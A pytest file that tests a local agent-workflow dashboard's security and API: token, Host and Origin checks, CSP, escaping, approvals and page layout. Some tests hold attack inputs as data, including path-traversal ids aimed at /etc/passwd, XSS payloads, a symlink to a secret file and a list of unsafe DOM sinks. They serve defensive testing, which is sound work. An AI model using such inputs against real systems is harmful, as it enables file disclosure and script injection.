"""The local dashboard (Task 13): token and origin checks, the JSON API, actions, SSE and the page."""

from __future__ import annotations

import ast
import base64
import dataclasses
import getpass
import hashlib
import http.client
import json
import os
import re
import subprocess
import sys
import threading
import time
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path

import pytest
import yaml

from agentflow import (
    backlog, backlog_cards,
    claims,
    config_edit,
    dashboard,
    hitl,
    layers,
    module_queue,
    pack,
    preflight,
    repo_context,
    repo_set,
)
from agentflow.config import RETRO_PIPELINE
from agentflow.events import LOCK_NAME
from agentflow.dashboard import PAGE_CSP, UI_DIR, UI_SCRIPTS, make_server
from agentflow.run_control import RUN_ACTIONS, available_actions, cancel, pause
from agentflow.state import Run, runs_root
from agentflow.views import _badge, _strip, lane_phases, step_title, workflow_view
from conftest import PYTHON_CONFIG, SPARSE_PACK, L, add_vuln_lane, awaiting, land_on_origin, run_git, session_with_transcript
from test_vuln import _alert

TOKEN = "k3y-" + "x" * 40
AGENTFLOW = Path(__file__).resolve().parents[1]


def page_source() -> str:
    """The page shell followed by each of its scripts, in load order: what the source-pinning tests read."""
    return "\n".join([(AGENTFLOW / "dashboard.html").read_text(encoding="utf-8"),
                      *((UI_DIR / name).read_text(encoding="utf-8") for name in UI_SCRIPTS)])


@dataclass
class Dash:
    server: object
    port: int
    flow: object
    spawned: list = field(default_factory=list)

    def request(self, method: str, path: str, body: bytes | dict | None = None, headers: dict | None = None,
                token: str | None = TOKEN) -> tuple[int, dict, bytes]:
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=60)  # only stops a hang; CI can be 5x slower
        sent = dict(headers or {})
        if token is not None and "X-Agentflow-Token" not in sent:
            sent["X-Agentflow-Token"] = token
        payload = json.dumps(body).encode("utf-8") if isinstance(body, dict) else body
        if payload is not None:
            sent.setdefault("Content-Type", "application/json")
        try:
            conn.request(method, path, body=payload, headers=sent)
            response = conn.getresponse()
            return response.status, {k.lower(): v for k, v in response.getheaders()}, response.read()
        finally:
            conn.close()

    def get(self, path: str, **kw) -> tuple[int, dict, bytes]:
        return self.request("GET", path, **kw)

    def post(self, path: str, body: dict | bytes | None = None, **kw) -> tuple[int, dict, bytes]:
        return self.request("POST", path, body=body if body is not None else {}, **kw)


@pytest.fixture
def dash(flow_repo, monkeypatch):
    spawned: list[dict] = []
    real_popen = subprocess.Popen

    def popen(command, *args, **kwargs):
        if isinstance(command, list) and "resume" in command:
            spawned.append({"command": command, **kwargs})
            return None
        return real_popen(command, *args, **kwargs)

    monkeypatch.setattr(subprocess, "Popen", popen)
    server = make_server(flow_repo.root, flow_repo.cfg, "127.0.0.1", 0, TOKEN)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    yield Dash(server, server.server_address[1], flow_repo, spawned)
    server.close()
    thread.join(timeout=5)


def ready(flow_repo, module: str = "crm", phase: str = "plan", lane: str = "feature") -> Run:
    params = {"topic": module} if lane == "design" else {"module": module}
    run = Run.create(flow_repo.cfg, flow_repo.root, lane, params)
    run.emit("phase_started", phase=phase)
    run.emit("phase_approval_raised", phase=phase, round=0, summary=f"Phase {phase} is done")
    hitl.approve(run, phase, by="me", hold=True)
    return run


def with_work(flow_repo, run: Run) -> Run:
    """Give `run` a checkout with one commit since its base, as `mark_done` needs."""
    base = flow_repo.head()
    run_git(flow_repo.root, "commit", "-q", "--allow-empty", "-m", "work")
    run.emit("run_updated", worktree=str(flow_repo.root), base_sha=base, branch="flow/feature/crm")
    run.emit("step_committed", key="build/impl", sha=flow_repo.head(), summary="")  # the runner's own, not a person's
    return run


def card_of(dash) -> dict:
    (card,) = payload(dash.get("/api/board")[2])["cards"]
    return card


def payload(body: bytes) -> dict:
    return json.loads(body.decode("utf-8"))


def new_events(run: Run, after: int) -> list[dict]:
    return [{k: v for k, v in e.items() if k not in ("seq", "ts", "by")} for e in run.events.read(after_seq=after)]


# --------------------------------------------------------------------------- the token and the request checks


def test_info_names_the_engine_version(dash):
    status, headers, body = dash.get("/api/info")
    assert status == 200 and headers["content-type"].startswith("application/json")
    assert json.loads(body) == {"name": "agentflow-harness", "version": pack.ENGINE_VERSION, "board_refresh_s": 2.0,
                               "inbox_legacy": False, "done_shown": 10,
                               "graph": {"enabled": False, "repos": False, "freshness": None},
                               "hosts": {"forge": "github", "tracker": "github"},
                               "integrations": {"github": True, "azure_devops": False, "github_enterprise": False, "gitlab": False, "gitlab_enterprise": False}}
    assert dash.get("/api/info", token=None)[0] == 403
    page = page_source()
    assert 'id="version"' in page and "/api/info" in page


def test_info_says_whether_the_legacy_inbox_is_on(dash):
    assert payload(dash.get("/api/info")[2])["inbox_legacy"] is False
    dash.server.cfg.dashboard["inbox_legacy"] = "yes"
    assert payload(dash.get("/api/info")[2])["inbox_legacy"] is False
    dash.server.cfg.dashboard["inbox_legacy"] = True
    assert payload(dash.get("/api/info")[2])["inbox_legacy"] is True


def test_info_carries_how_many_done_cards_show(dash):
    assert payload(dash.get("/api/info")[2])["done_shown"] == 10
    dash.server.cfg.dashboard["done_shown"] = 0
    assert payload(dash.get("/api/info")[2])["done_shown"] == 10
    dash.server.cfg.dashboard["done_shown"] = 3
    assert payload(dash.get("/api/info")[2])["done_shown"] == 3


def test_info_carries_the_board_refresh(dash):
    assert payload(dash.get("/api/info")[2])["board_refresh_s"] == 2.0
    dash.server.cfg.dashboard["board_refresh_s"] = 7
    assert payload(dash.get("/api/info")[2])["board_refresh_s"] == 7


def test_info_ignores_an_unusable_board_refresh(dash):
    for bad in ("x", True, 0.01, 1000, float("nan")):
        dash.server.cfg.dashboard["board_refresh_s"] = bad
        assert payload(dash.get("/api/info")[2])["board_refresh_s"] == 2.0, bad
    dash.server.cfg.dashboard["board_refresh_s"] = 5
    assert payload(dash.get("/api/info")[2])["board_refresh_s"] == 5.0


def test_the_open_tab_reloads_on_a_second_click():
    main = (UI_DIR / "main.js").read_text(encoding="utf-8")
    assert 'if (location.hash === "#/" + name) route();' in main


def test_api_rejects_without_token(dash):
    status, headers, body = dash.get("/api/board", token=None)
    assert status == 403 and body == b""
    assert dash.get("/api/board", token="wrong")[0] == 403
    assert dash.get("/api/board", token="")[0] == 403
    assert dash.get("/api/events", token=None)[0] == 403
    assert dash.post("/api/runs/x/approve", token=None)[0] == 403
    assert dash.get("/no-such-page", token=None)[0] == 403  # nothing, not even a 404, without the token
    status, headers, body = dash.get("/api/board")
    assert status == 200 and headers["content-type"].startswith("application/json")
    assert payload(body)["columns"][0] == "Backlog"
    assert dash.get(f"/api/board?token={TOKEN}", token=None)[0] == 200
    assert dash.get("/api/agents")[0] == 200


def test_the_board_names_the_work_source_kind_and_the_skipped_files(dash):
    data = payload(dash.get("/api/board")[2])
    assert data["backlog_skipped"] == [] and data["work_source_kind"] == "capability_map"


def test_security_headers_on_every_response(dash):
    for status, headers, _ in (dash.get("/api/board"), dash.get("/api/board", token=None), dash.get("/", token=None)):
        assert headers["x-content-type-options"] == "nosniff"
        assert headers["cache-control"] == "no-store"
        assert headers["referrer-policy"] == "no-referrer"
        assert "frame-ancestors 'none'" in headers["content-security-policy"]
        assert "default-src 'none'" in headers["content-security-policy"]


def test_bad_host_is_refused(dash):
    assert dash.get("/api/board", headers={"Host": "evil.example"})[0] == 403
    assert dash.get("/api/board", headers={"Host": f"evil.example:{dash.port}"})[0] == 403
    assert dash.get("/api/board", headers={"Host": "127.0.0.1:1"})[0] == 403
    assert dash.get("/api/board", headers={"Host": f"localhost:{dash.port}"})[0] == 200


def test_bad_origin_is_refused(dash):
    run = awaiting(dash.flow)
    status, _, body = dash.post(f"/api/runs/{run.id}/pause", headers={"Origin": "https://evil.example"})
    assert status == 403 and body == b""
    assert dash.post(f"/api/runs/{run.id}/pause", headers={"Origin": "null"})[0] == 403
    assert dash.post(f"/api/runs/{run.id}/pause", headers={"Origin": f"http://127.0.0.1:{dash.port}"})[0] == 200
    run.refresh()
    assert [e["by"] for e in dash.flow.events(run, "run_paused")] == ["dashboard"]


def test_post_bodies_are_json_and_capped(dash):
    run = awaiting(dash.flow)
    url = f"/api/runs/{run.id}/reject"
    assert dash.post(url, b"note=x", headers={"Content-Type": "application/x-www-form-urlencoded"})[0] == 415
    assert dash.post(url, b"{not json")[0] == 400
    assert dash.post(url, b"[1, 2]")[0] == 400
    big = json.dumps({"note": "x" * (65 * 1024)}).encode("utf-8")
    assert dash.post(url, big)[0] == 413
    status, _, body = dash.post(url, {"note": 42})
    assert status == 400 and "note" in payload(body)["error"]
    run.refresh()
    assert run.state["refine"] is None and dash.spawned == []


def test_run_ids_cannot_escape_the_runs_root(dash):
    awaiting(dash.flow)
    for path in ("/api/runs/..%2F..%2Fetc%2Fpasswd", "/api/runs/../../etc/passwd", "/api/runs/%2e%2e",
                 "/api/runs/20261030-0000-feature-nope", "/api/runs/20261030-0000-feature-crm%00",
                 "/api/runs/crm"):  # a part of an id is not an id here
        assert dash.get(path)[0] == 404, path
    assert dash.post("/api/runs/..%2F..%2Fx/approve")[0] == 404
    assert dash.get("/api/runs")[0] == 404


def test_unknown_routes_and_actions(dash):
    run = awaiting(dash.flow)
    assert dash.get("/api/nothing")[0] == 404
    assert dash.post(f"/api/runs/{run.id}/explode")[0] == 404
    assert dash.request("DELETE", f"/api/runs/{run.id}")[0] in (403, 404, 405, 501)
    assert dash.get("/api/board?lane=nope")[0] == 404


# --------------------------------------------------------------------------- data


@pytest.mark.parametrize("to_phase, column, badge", [
    ("define", "define", "stopped after define"),
    ("ship", "Done", "done"),
    (None, "Done", "done"),
])
def test_a_finished_run_shows_where_it_stopped(dash, to_phase, column, badge):
    run = dash.flow.new_run()
    run.emit("run_options", to_phase=to_phase)
    run.emit("phase_started", phase=to_phase or "ship")
    run.emit("run_finished")
    card = payload(dash.get("/api/board")[2])["cards"][0]
    assert (card["column"], card["badge"]) == (column, badge)


@pytest.mark.parametrize("ending", ["stopped_after_define", "cancelled"])
def test_an_archived_run_moves_to_done_and_says_it_was_archived(dash, ending):
    run = dash.flow.new_run()
    if ending == "cancelled":
        run.emit("phase_started", phase="define")
        run.emit("run_cancelled", by="me")
    else:
        run.emit("run_options", to_phase="define")
        run.emit("phase_started", phase="define")
        run.emit("run_finished")
    assert payload(dash.get("/api/board")[2])["cards"][0]["column"] == "define"
    run.emit("run_archived", by="me")
    card = payload(dash.get("/api/board")[2])["cards"][0]
    assert (card["column"], card["badge"]) == ("Done", "archived")


def test_a_held_run_says_why_and_until_when(dash, monkeypatch):
    # `time.tzset` is missing on some Python builds (uv's macOS 3.12.11): the time then shows in the host's zone
    can_set_zone = hasattr(time, "tzset")
    if can_set_zone:
        monkeypatch.setenv("TZ", "Asia/Ho_Chi_Minh")
        time.tzset()
    until = "2026-10-31T09:30:00+00:00"
    run = dash.flow.new_run()
    run.emit("run_held", key="build/impl", reason="usage limit", until=until)
    lock = run.lock()
    assert lock.acquire()
    try:
        card = payload(dash.get("/api/board")[2])["cards"][0]
        local = datetime.fromisoformat(until).astimezone().strftime("%H:%M")
    finally:
        lock.release()
        if can_set_zone:
            monkeypatch.undo()
            time.tzset()
    if can_set_zone:
        assert local == "16:30"  # the badge shows local time, not UTC
    assert (card["status"], card["badge"]) == ("held", f"held until {local} (usage limit)")


def test_spend_today_counts_a_resumed_session_once(dash):
    run = dash.flow.new_run()
    run.emit("agent_exited", session_id="s-1", exit_code=0, cost=2.2046758)
    run.emit("agent_exited", session_id="s-1", exit_code=0, cost=2.3711376)
    assert payload(dash.get("/api/board")[2])["spend_today"] == 2.37


def test_a_card_shows_the_soft_and_the_hard_budget(dash):
    from agentflow.views import board_table, metrics_view

    defaults = dash.flow.cfg.defaults
    run = dash.flow.new_run()
    data = payload(dash.get("/api/board")[2])
    (card,) = data["cards"]
    assert (card["soft_budget"], card["budget"]) == (defaults.run_budget_usd, defaults.run_budget_hard_usd)
    assert (data["run_budget_usd"], data["run_budget_hard_usd"]) == (defaults.run_budget_usd, defaults.run_budget_hard_usd)
    assert f"$0.00/${defaults.run_budget_usd:.0f}·${defaults.run_budget_hard_usd:.0f}" in board_table(data)
    detail = payload(dash.get(f"/api/runs/{run.id}")[2])
    assert detail["facts"]["soft_budget_usd"] == defaults.run_budget_usd
    (row,) = metrics_view(dash.flow.root, dash.flow.cfg)["runs"]
    assert (row["soft_budget"], row["budget"]) == (defaults.run_budget_usd, defaults.run_budget_hard_usd)
    source = page_source()
    for needle in ("card.soft_budget", "facts.soft_budget_usd", "r.soft_budget", "data.run_budget_hard_usd"):
        assert needle in source


def test_board_and_run_detail(dash):
    planning = awaiting(dash.flow, "staff-auth")
    planning.progress_path().write_text("# Tiến độ\n\n- bước 1 xong\n", encoding="utf-8")
    status, _, body = dash.get("/api/board")
    data = payload(body)
    assert status == 200 and [c["column"] for c in data["cards"]] == ["plan"]
    assert data["needs_human"][0]["key"] == "plan_approved"

    status, _, body = dash.get(f"/api/runs/{planning.id}")
    detail = payload(body)
    assert status == 200 and detail["run_id"] == planning.id
    assert "Tiến độ" in detail["progress"]
    assert detail["session_count"] == 0 and "transcript" not in detail and "transcript_file" not in detail
    assert detail["recent"][0]["type"] == "phase_approval_raised"
    assert detail["attach"] == f"agentflow attach {planning.id}"


@pytest.mark.parametrize("key, title", [
    ("build/build/task-9/implement/resolve-2", "Task 9 · implement · resolver 2"),
    ("build/build/task-9/implement", "Task 9 · implement"),
    ("plan/plan", "plan"),
    ("define/draft", "define · draft"),
    ("verify/loop/r2/fix", "verify · loop · round 2 · fix"),
])
def test_a_step_key_reads_as_words(key, title):
    assert step_title(key) == title


def test_run_detail_is_slim_unless_raw_is_asked(dash):
    run = awaiting(dash.flow)
    detail = payload(dash.get(f"/api/runs/{run.id}")[2])
    assert "state" not in detail and detail["actions"] == ["approve", "reject", "pause", "cancel"]
    assert detail["label"] == "crm" and detail["waiting"]["kind"] == "phase_approval"
    rail = {p["phase"]: p for p in detail["stage_rail"]}
    assert rail["plan"]["note"] == "waiting on you" and rail["build"]["status"] == "not reached"
    assert "state" in payload(dash.get(f"/api/runs/{run.id}?raw=1")[2])


def test_the_rail_names_a_refine_round(dash):
    run = awaiting(dash.flow)
    hitl.reject(run, "plan", "me", "redo")
    rail = {p["phase"]: p for p in payload(dash.get(f"/api/runs/{run.id}")[2])["stage_rail"]}
    assert "refine 1" in rail["plan"]["note"]


def test_a_card_shows_a_review_a_refine_round_skipped(dash):
    run = dash.flow.new_run({"module": "crm"})
    run.emit("phase_started", phase="build")
    run.emit("step_started", key="build/build/task-2/implement", phase="build", task={"n": 2, "of": 3})
    run.emit("review_skipped", key="build/build/task-2/review", reason="unchanged", round=1)
    run.emit("review_skipped", key="plan/plan/task-1/review", reason="unchanged", round=1)  # not this phase's
    assert card_of(dash)["review_skipped"] == [{"key": "build/build/task-2/review", "task": 2, "reason": "unchanged"}]
    run.emit("review_result", key="build/build/task-2/review", round=1, findings=[], blocking=0, blocking_findings=[])
    assert card_of(dash)["review_skipped"] == []  # a review that ran replaces the skip
    source = page_source()
    assert re.search(r"review_skipped[^\n]*gate-skip", source)  # drawn in the existing skipped style


def test_tails_never_follow_symlinks_out_of_the_run(dash, tmp_path):
    run = awaiting(dash.flow)
    secret = tmp_path / "secret.txt"
    secret.write_text("TOP SECRET\n", encoding="utf-8")
    run.progress_path().symlink_to(secret)
    status, _, body = dash.get(f"/api/runs/{run.id}")
    assert status == 200 and b"TOP SECRET" not in body


def test_untrusted_text_is_escaped_in_json(dash):
    run = awaiting(dash.flow)
    note = "Sửa lại <script>alert(1)</script> & <img src=x onerror=alert(2)>"
    hitl.reject(run, "plan", "me", note)
    status, _, body = dash.get(f"/api/runs/{run.id}")
    assert status == 200 and b"<script>" not in body and b"<img" not in body
    assert payload(body)["facts"]["refine"]["note"] == note


def test_the_inbox_lists_each_decision(dash):
    run = awaiting(dash.flow, phase="define")
    view = payload(dash.get("/api/inbox")[2])
    (item,) = view["items"]
    assert item["run_id"] == run.id and item["title"] == "Approve the spec" and item["approve_note"] == "none"
    assert view["counts"] == {"approval": 1, "question": 0, "stop": 0, "watch": 0}


def test_the_inbox_needs_the_token_and_our_host(dash):
    assert dash.get("/api/inbox", token=None)[0] == 403
    assert dash.get("/api/inbox", headers={"Host": "evil.example"})[0] == 403
    assert dash.post("/api/inbox")[0] == 404


def test_untrusted_inbox_text_is_escaped_in_json(dash):
    run = dash.flow.new_run()
    run.emit("phase_started", phase="build")
    hitl.raise_hitl(dash.flow.cfg, run, "blocked", "build/x", "<script>alert(1)</script>")
    body = dash.get("/api/inbox")[2]
    assert b"<script>" not in body and b"\\u003cscript\\u003e" in body


def test_page_is_served_with_a_nonce_and_no_unsafe_dom_sinks(dash):
    status, headers, body = dash.get("/", token=None)
    assert status == 200 and headers["content-type"].startswith("text/html")
    csp = headers["content-security-policy"]
    nonce = re.search(r"'nonce-([A-Za-z0-9_\-]+)'", csp).group(1)
    page = body.decode("utf-8")
    assert f'<script nonce="{nonce}" src="/ui/core.js"></script>' in page and "{{" not in page
    assert PAGE_CSP == ("default-src 'none'; script-src 'nonce-{n}'; style-src 'nonce-{n}'; connect-src 'self'; "
                        "img-src data:; base-uri 'none'; form-action 'none'; frame-ancestors 'none'")
    assert "connect-src 'self'" in csp and "'unsafe-inline'" not in csp and "'unsafe-eval'" not in csp
    assert dash.get("/", token=None)[1]["content-security-policy"] != csp  # a fresh nonce each time

    source = page_source()
    for sink in ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "eval(", "new Function",
                 "setTimeout(\"", "setTimeout('", " style=\"", "javascript:"):
        assert sink not in source, sink
    assert not re.search(r"https?://", source)  # no external scripts, fonts or requests
    assert "textContent" in source and "EventSource" in source and "prefers-color-scheme" in source
    assert "X-Agentflow-Token" in source


def test_the_page_loads_each_ui_script_once_in_order(dash):
    status, headers, body = dash.get("/", token=None)
    nonce = re.search(r"'nonce-([A-Za-z0-9_\-]+)'", headers["content-security-policy"]).group(1)
    tags = re.findall(r'<script nonce="([^"]+)" src="/ui/([a-z_]+\.js)"></script>', body.decode("utf-8"))
    assert tags == [(nonce, name) for name in UI_SCRIPTS]
    assert "<script nonce" not in body.decode("utf-8").replace('<script nonce="%s" src=' % nonce, "")  # no inline script


def test_every_ui_file_is_listed():
    assert sorted(p.name for p in UI_DIR.glob("*.js")) == sorted(UI_SCRIPTS)
    assert UI_SCRIPTS[0] == "core.js" and UI_SCRIPTS[-1] == "main.js"


def test_the_page_shell_loads_user_settings_after_settings(dash):
    body = dash.get("/", token=None)[2].decode("utf-8")
    tags = re.findall(r'<script nonce="[^"]+" src="/ui/([a-z_]+\.js)"></script>', body)
    assert tags[tags.index("folder_picker.js") + 1] == "settings.js"  # fieldInput hands its path lists to it
    assert tags[tags.index("settings.js") + 1] == "user_settings.js"
    assert tags[tags.index("user_settings.js") + 1:][:5] == ["connect_form.js", "connect_gitlab.js", "connect.js", "settings_rows.js", "settings_page.js"]
    for node in ('id="set-scope-you"', 'id="set-scope-repo"', 'id="set-repo-name"', 'id="set-count-you"', 'id="set-count-repo"',
                 'id="scope-you"', 'id="scope-repo"', 'id="user-path"', 'id="settings-path"', 'id="user-prompt"', 'id="set-nav"',
                 'id="set-body"', 'id="settings-text"', 'id="set-foot"', 'id="set-foot-status"', 'id="set-foot-other"',
                 'id="set-discard"', 'id="set-review"'):
        assert node in body, node
    assert body.index('id="set-scope-you"') < body.index('id="set-nav"') < body.index('id="set-body"') < body.index('id="set-review"')
    assert "Your settings" in body


def test_tokens_loads_before_the_metrics_tab_and_reads_no_dom():
    assert UI_SCRIPTS.index("tokens.js") + 1 == UI_SCRIPTS.index("metrics.js")
    tokens = (UI_DIR / "tokens.js").read_text(encoding="utf-8")
    assert "document" not in tokens and "innerHTML" not in tokens


def test_the_page_loads_repos_js_after_core_js(dash):
    assert UI_SCRIPTS[0] == "core.js" and UI_SCRIPTS[1] == "repos.js"
    status, headers, body = dash.get("/ui/repos.js", token=None)
    assert status == 200 and b"function pickRepo" in body
    shell = dash.get("/", token=None)[2].decode("utf-8")
    assert 'id="repos"' in shell and '<nav id="repos" hidden aria-label="Repositories">' in shell
    assert shell.index("<h1>agentflow</h1>") < shell.index('id="version"') < shell.index('id="repos"')


def test_the_header_is_three_rows_with_the_version_in_the_brand():  # spec agentflow-dashboard-header-proposal § Design
    page = (AGENTFLOW / "dashboard.html").read_text(encoding="utf-8")
    head = page[page.index("<header>"):page.index("</header>")]
    nav, ctx = head.index('class="hrow hrow-nav"'), head.index('class="hrow hrow-ctx"')
    tools = head.index('class="hrow hrow-tools board-filters"')
    tabs = head.index('class="htabs"')
    brand = head[head.index('<div class="brand">'):head.index("</div>", head.index('<div class="brand">'))]
    assert "<h1>agentflow</h1>" in brand and '<span id="version" class="ver" hidden></span>' in brand
    assert nav < head.index('<div class="brand">') < tabs < ctx < tools < head.index('id="usage-note"')
    order = [head.index(f'id="tab-{n}"') for n in ("board", "workflow", "agents", "metrics", "lessons", "graph")]
    assert tabs < order[0] and order == sorted(order)
    right = [head.index(f'id="{i}"') for i in ("new-task", "tab-inbox", "tab-settings", "live")]
    assert order[-1] < right[0] and right == sorted(right) and right[-1] < ctx
    assert ctx < head.index('id="repos"') < head.index('class="hstats"') < head.index('id="summary"') \
        < head.index('id="usage"') < head.index('<div id="board-filters" class="hrow hrow-tools board-filters" role="search">') < tools
    assert 'class="hstatus"' not in head
    new_task = head[head.index('id="new-task"'):head.index("</button>", head.index('id="new-task"'))]
    assert 'aria-label="New task"' in new_task and '<span class="newtask-label"> New task</span>' in new_task
    board = page[page.index('<section id="board-view">'):page.index('<section id="workflow-view"')]
    assert 'id="board-filters"' not in board and page.count('id="board-filters"') == 1
    for tab, name in (("tab-inbox", "Inbox"), ("tab-settings", "Settings")):
        button = head[head.index(f'id="{tab}"'):head.index("</button>", head.index(f'id="{tab}"'))]
        assert f'title="{name}"' in button and button.count("<svg") == 1 and 'aria-hidden="true"' in button
        assert f'<span class="vh">{name}</span>' in button and "xmlns" not in button
    assert '<span id="inbox-count" class="hbadge" hidden></span>' in head


def test_the_header_css_cuts_nothing_and_follows_the_header_height():
    page = (AGENTFLOW / "dashboard.html").read_text(encoding="utf-8")
    css = page[:page.index("</style>")]

    def rule(sel):
        return css[css.index(sel + " {"):css.index("}", css.index(sel + " {"))]

    assert "#summary.cut" not in css and ".hstatus" not in css
    assert "white-space: nowrap" in rule(".hseg") and "flex-wrap: wrap" in rule(".hstats")
    assert "display: contents" in rule("#summary")
    for sel in (".hseg", ".hstats", "#summary", ".brand", ".ver", ".hrow-ctx"):
        assert "text-overflow" not in rule(sel) and "overflow: hidden" not in rule(sel), sel
    note = css[css.index("#usage-note {"):css.index("}", css.index("#usage-note {"))]
    assert "flex: 1 1 260px" not in css and not re.search(r"[{;\s]order:", note) and "flex: 1 1 100%" in note
    assert "top: 64px" not in css and "top: 112px" not in css
    assert css.count("var(--header-h, 96px)") >= 4  # both tops and both max-heights
    assert css.count("scroll-margin-top: calc(var(--header-h, 96px) + 12px)") == 2  # .sec and .frow
    badge = css[css.index(".hbadge {"):css.index("}", css.index(".hbadge {"))]
    assert ".vh {" in css and "background: var(--wait)" in badge and "border-radius: 999px" in badge
    main = (UI_DIR / "main.js").read_text(encoding="utf-8")
    assert "typeof ResizeObserver" in main and '"--header-h"' in main


def test_the_inbox_and_agents_views_have_an_all_repositories_chip(dash):
    shell = dash.get("/", token=None)[2].decode("utf-8")
    assert '<button id="inbox-all" type="button" aria-pressed="true" hidden>All repositories</button>' in shell
    assert re.search(r'<[a-z]+ id="agents-all"[^>]* hidden', shell)
    assert shell.index('id="inbox-group-kind"') < shell.index('id="inbox-all"') < shell.index('id="inbox-hint"')
    assert shell.index('id="agents-view"') < shell.index('id="agents-all"') < shell.index('id="agents-summary"')


def test_the_page_streams_every_repository():
    main = (UI_DIR / "main.js").read_text(encoding="utf-8")
    assert "/api/events?all=1&quiet=1&token=" in main and "/api/events?quiet=1&token=" not in main


def test_repos_js_draws_repository_text_as_text():
    repos = (UI_DIR / "repos.js").read_text(encoding="utf-8")
    assert "innerHTML" not in repos and "textContent" in repos
    assert "aria-pressed" in repos and "NO_REPO_TEXT" in repos


def test_no_ui_script_writes_a_hash_route_by_hand():
    # every link and jump goes through routeHash, so it carries the selected repository's prefix
    for name in UI_SCRIPTS:
        if name == "run.js":
            continue
        source = (UI_DIR / name).read_text(encoding="utf-8")
        code = "\n".join(line.split("//")[0] for line in source.splitlines())
        assert not re.findall(r'"#/[a-z]+[/"?]', code), name


def test_markdown_loads_before_the_run_page():
    assert UI_SCRIPTS.index("markdown.js") < UI_SCRIPTS.index("run.js")
    assert UI_SCRIPTS.index("markdown.js") == UI_SCRIPTS.index("dialogs.js") + 1
    assert "innerHTML" not in (UI_DIR / "markdown.js").read_text(encoding="utf-8")


def test_ui_scripts_need_no_token_but_keep_the_host_check(dash):
    status, headers, body = dash.get("/ui/core.js", token=None)
    assert status == 200 and headers["content-type"] == "text/javascript; charset=utf-8"
    assert headers["cache-control"] == "no-store" and headers["x-content-type-options"] == "nosniff"
    assert b"const TOKEN" in body
    assert dash.get("/ui/core.js", token=None, headers={"Host": "evil.example"})[0] == 403


@pytest.mark.parametrize("path", ["/ui/evil.js", "/ui/../dashboard.py", "/ui/%2e%2e/dashboard.py",
                                  "/ui/core.js/", "/ui/CORE.js", "/ui/dashboard.html"])
def test_only_listed_ui_scripts_are_served(dash, path):
    assert dash.get(path)[0] == 404


# --------------------------------------------------------------------------- actions


def test_dashboard_approve_equals_cli(dash):
    cli_run = awaiting(dash.flow, "cli")
    web_run = awaiting(dash.flow, "web")
    cli_after, web_after = cli_run.events.last_seq(), web_run.events.last_seq()
    hitl.approve(cli_run, "plan", by="someone", hold=True)
    status, _, body = dash.post(f"/api/runs/{web_run.id}/approve", {"target": "plan"})
    assert status == 200 and payload(body)["resumed"] is False
    web_events = new_events(web_run, web_after)
    assert web_events[0].pop("produced") == []  # the page records what the phase produced; the CLI records nothing
    assert web_events == new_events(cli_run, cli_after)
    assert [e["by"] for e in web_run.events.read(after_seq=web_after)] == ["dashboard", "dashboard"]
    web_run.refresh()
    assert web_run.state["phases"]["plan"]["status"] == "approved" and web_run.state["waiting"] is None
    assert dash.spawned == []

    status, _, body = dash.post(f"/api/runs/{web_run.id}/approve", {"target": "plan"})  # a second actor
    assert status == 409 and dash.spawned == []


CONSTRAINT_KEY = "build/build/task-2/commit"
CONSTRAINT_OVERRIDE = {"guardrails": {"constraint_override": {"trailer": "Constraints-Approved-By", "gates": ["floor"]}}}


def constraint_stop(dash, monkeypatch):
    """A run started on a config whose `floor` gate is a constraint gate, stopped on that gate. The dashboard's own
    config (loaded before) names no constraint gate: only the run's trusted config does."""
    from agentflow.config_trust import start_options

    monkeypatch.delenv("AGENTFLOW_STEP", raising=False)  # a person's dashboard, even when an agent session runs the suite
    monkeypatch.delenv("AGENTFLOW_RUN", raising=False)
    # The OS user is `runner` on CI's hosted machines, the name the runner's own approvals carry (`autonomy.AUTO_BY`),
    # which a constraint approval refuses: pin a person's name so the dashboard's `getpass.getuser()` is one.
    monkeypatch.setattr(getpass, "getuser", lambda: "a-person")
    cfg = dash.flow.configure(CONSTRAINT_OVERRIDE)
    run = dash.flow.new_run()
    run.emit("run_options", **start_options(cfg.path))
    run.emit("phase_started", phase="build")
    run.emit("gate_result", key=CONSTRAINT_KEY, gate="floor", passed=False, skipped=False, reason="", log=None,
             duration_s=0.1, tree="t")
    hitl.raise_hitl(cfg, run, "gate_failed", CONSTRAINT_KEY, "Gates failed: floor.", notify=False)
    return run


def test_approve_passes_constraint(dash, monkeypatch):
    run = constraint_stop(dash, monkeypatch)
    status, _, body = dash.post(f"/api/runs/{run.id}/approve", {"target": CONSTRAINT_KEY, "constraint": True})
    assert status == 200, body
    (approved,) = [e for e in run.events.read() if e["type"] == "hitl_approved"]
    assert approved["constraint"] is True and approved["key"] == CONSTRAINT_KEY
    assert approved["by"] == "a-person"  # the trailer names the person, as the CLI's default does


def test_a_plain_approve_of_a_constraint_stop_is_not_a_constraint(dash, monkeypatch):
    run = constraint_stop(dash, monkeypatch)
    assert dash.post(f"/api/runs/{run.id}/approve", {"target": CONSTRAINT_KEY})[0] == 200
    (approved,) = [e for e in run.events.read() if e["type"] == "hitl_approved"]
    assert "constraint" not in approved and approved["by"] == "dashboard"  # only a constraint approval names the user


def test_a_constraint_approval_with_no_failed_constraint_gate_is_a_409(dash, monkeypatch):
    run = constraint_stop(dash, monkeypatch)
    run.emit("gate_result", key=CONSTRAINT_KEY, gate="floor", passed=True, skipped=False, reason="", log=None,
             duration_s=0.1, tree="t")
    status, _, body = dash.post(f"/api/runs/{run.id}/approve", {"target": CONSTRAINT_KEY, "constraint": True})
    assert status == 409 and "no constraint gate failed" in payload(body)["error"]
    assert not [e for e in run.events.read() if e["type"] == "hitl_approved"]


@pytest.mark.parametrize("constraint", ["yes", 1, 0, "true", [True], {}])
def test_a_non_bool_constraint_is_a_400(dash, monkeypatch, constraint):
    run = constraint_stop(dash, monkeypatch)
    status, _, body = dash.post(f"/api/runs/{run.id}/approve", {"target": CONSTRAINT_KEY, "constraint": constraint})
    assert status == 400 and "constraint" in payload(body)["error"]
    assert not [e for e in run.events.read() if e["type"] == "hitl_approved"]


def test_approve_records_what_the_page_showed(dash):
    run = awaiting(dash.flow, phase="define")
    viewed = [{"path": "docs/specs/x.md", "sha": "a" * 40}]
    assert dash.post(f"/api/runs/{run.id}/approve", {"viewed": viewed})[0] == 200
    (event,) = [e for e in run.events.read() if e["type"] == "phase_approved"]
    assert event["viewed"] == viewed and event["by"] == "dashboard"


def test_a_dashboard_phase_approval_records_what_the_phase_produced(dash, spec_run):
    spec_run.run.emit("phase_approval_raised", phase="plan", round=0, summary="plan is done")
